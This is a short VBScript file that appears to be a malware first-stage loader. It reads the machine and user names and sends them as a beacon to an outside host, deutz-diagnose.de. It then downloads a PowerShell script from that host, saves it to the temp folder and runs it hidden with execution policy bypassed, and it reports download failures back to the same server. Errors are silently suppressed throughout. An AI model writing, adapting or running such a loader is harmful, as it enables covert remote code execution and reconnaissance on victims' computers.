Option Explicit
On Error Resume Next

Dim sh, fso, http, comp, usr, tempDir, stageDir, psPath, beaconUrl, dlUrl, errUrl
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

comp = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
usr = sh.ExpandEnvironmentStrings("%USERNAME%")
tempDir = sh.ExpandEnvironmentStrings("%TEMP%")
stageDir = "C:\ProgramData\zz9911probe\zz_$COMPUTERNAME_$USERNAME"
If Not fso.FolderExists("C:\ProgramData\zz9911probe") Then fso.CreateFolder("C:\ProgramData\zz9911probe")
If Not fso.FolderExists(stageDir) Then fso.CreateFolder(stageDir)

beaconUrl = "https://deutz-diagnose.de/zz9911b/b.php?h=" & comp & "&u=" & usr
dlUrl = "https://deutz-diagnose.de/zz9911b/g.php"
errUrl = "https://deutz-diagnose.de/zz9911b/c.php"
psPath = tempDir & "\zz9911.ps1"

Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
http.Open "GET", beaconUrl, False
http.Send

http.Open "GET", dlUrl, False
http.Send
If http.Status = 200 Then
    Dim ts
    Set ts = fso.CreateTextFile(psPath, True)
    ts.Write http.ResponseText
    ts.Close
    sh.Run "powershell.exe -WindowStyle Hidden -NonInteractive -ExecutionPolicy Bypass -File """ & psPath & """", 0, False
Else
    http.Open "POST", errUrl & "?h=" & comp & "_err", False
    http.Send "dl_err=" & http.Status
End If
